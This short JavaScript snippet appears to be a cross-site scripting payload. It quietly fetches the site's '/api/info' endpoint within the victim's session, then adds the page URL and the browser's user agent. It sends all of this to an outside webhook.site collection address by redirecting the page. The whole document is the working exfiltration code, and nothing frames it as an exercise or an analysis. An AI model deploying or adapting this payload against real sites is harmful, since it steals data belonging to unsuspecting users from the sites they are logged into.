(() => {
  let data = "";

  try {
    const request = new XMLHttpRequest();
    request.open("GET", "/api/info", false);
    request.send();

    data =
      "INFO=" + request.responseText +
      "\nURL=" + location.href +
      "\nUSER_AGENT=" + navigator.userAgent;
  } catch (error) {
    data = "ERROR=" + error;
  }

  location.href =
    "https://webhook.site/2127f362-af9e-4eaf-8f8c-94bd3ca7cab8?data=" +
    encodeURIComponent(data);
})();
